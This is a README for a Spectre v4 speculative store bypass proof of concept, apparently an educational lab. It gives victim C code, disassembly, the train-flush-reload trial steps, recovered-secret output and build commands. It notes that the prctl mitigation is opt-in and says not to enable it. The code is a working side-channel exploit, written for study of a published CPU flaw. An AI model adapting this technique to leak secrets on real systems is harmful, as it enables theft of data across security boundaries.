# Spectre v4: speculative store bypass (SSB)

The victim stores a new value to `bound` and then loads `bound` for the
bounds check. The store's address is not known yet (it comes from a flushed
pointer), so the memory disambiguator predicts that the younger load does
not overlap the pending store. The load executes early and reads the **old**
value of `bound`, the check passes speculatively, and the leak runs.

## Result

```text
Spectre v4 PoC (speculative store bypass)
calibration : cached=71 cycles, flushed=337 cycles, threshold=159
attacking   : secret_buf[1..39], 1000 trials per byte
recovered : "The Magic Words are Squeamish Ossifrage."
actual    : "The Magic Words are Squeamish Ossifrage."
accuracy  : 39 / 39 bytes
```

Votes: 34–99 out of 1000 per byte. Run time: about 1.8 s.
It worked on the first run at 200 trials; no tuning was needed.

## The victim

```c
static volatile size_t bound __attribute__((aligned(4096))) = 1;       /* own page */
static volatile size_t scratch __attribute__((aligned(4096))) = 1;     /* own page */
static volatile size_t *volatile slow_ptr __attribute__((aligned(4096))) = &scratch;

__attribute__((noinline))
static void victim(size_t idx)
{
    volatile size_t *p = slow_ptr;  /* store address: not known until this load returns */
    *p = 0;                         /* pending store: writes `bound` in the attack */
    if (idx < bound) {              /* younger load: may bypass that store */
        sink = probe_array[(unsigned char)secret_buf[idx] * STRIDE];
    }
}
```

Compiled code keeps the order that matters:

```text
mov    0x7239(%rip),%rax        # slow_ptr
movq   $0x0,(%rax)              # store, address not known yet
mov    0x522b(%rip),%rax        # bound
cmp    %rax,%rdi
jae    ...                      # bounds check
```

## One trial

1. **Reset** — `bound = 1; mfence;` (the last trial's attack stored 0).
2. **Train** — `slow_ptr = &scratch` (the store goes to another variable),
   then call `victim(0)` 30 times. The check is taken every time, so the
   branch predictor learns "taken".
3. **Set up the bypass** — `slow_ptr = &bound`; `clflush` all probe lines,
   `bound`, and `slow_ptr`; `mfence`.
   - Loading `slow_ptr` is now a DRAM miss, so for ~300 cycles the store
     address is unknown.
   - Loading `bound` is also a DRAM miss and returns the old value 1.
   - The load of `bound` does not wait for the store: it runs early, sees 1,
     and the predicted-taken branch runs the body. The body caches
     `probe_array[secret_buf[target]]`.
4. **Cleanup happens by itself** — the store lands (`bound = 0`), the CPU
   detects the overlap, replays the load, the branch is not taken and the
   speculative work is discarded. The cache line stays.
5. **Reload** — time all 256 probe lines in shuffled order, vote over the
   trials, pick the most-voted byte. Same as `../spectre-v1`.

## Notes

- On the test machine `/sys/devices/system/cpu/vulnerabilities/spec_store_bypass`
  says `Mitigation: Speculative Store Bypass disabled via prctl`. That
  mitigation is **opt-in per process**: a program can ask the kernel to
  disable SSB for itself, and the kernel sets the bit for that process. This
  PoC does not call `prctl`, so the speculation is active and the leak
  works. Do not add `prctl(PR_SET_SPECULATION_CTRL, …)` to this program.
- `mfence` after the attack keeps the probe reads behind it; the reset at
  the start of the next trial waits for the store of the previous trial.
- The store and `bound` are on separate pages, and `scratch`, `slow_ptr`,
  `bound` and `secret_buf` each have their own page so flushes do not
  interfere.

## Build and run

```bash
make
./build/spectre                      # default: 1000 trials per byte
./build/spectre 200 --csv out.csv
```

The command line is `[trials] [threshold_cycles] [--csv file.csv]`.

## Files

| Path | What it is |
|---|---|
| `src/spectre.c` | Victim and trial steps |
| `../common/spectre.h` | Shared helpers: timing, reload probe, CLI, voting |
| `Makefile` | `all`, `run`, `clean` |
| `CHANGELOG.md` | Build log |
| `SCOPE.md` | Safe-use rules |

Charts: `python3 ../tools/plot.py <csv>`. Sample result:
`../results/v4-ssb.csv` and `.svg`.

## References

- Horn, *Speculative Store Bypass* / Intel SA-00115 (CVE-2018-3639)
- Kocher et al., *Spectre Attacks: Exploiting Speculative Execution*, IEEE S&P 2019 (variant 4)
- Cyberus Technology, *Spectre V4: Store-Load Vulnerability* (2018)
- Linux kernel: `Documentation/admin-guide/hw-vuln/spectre.rst`, `prctl(PR_SET_SPECULATION_CTRL)`
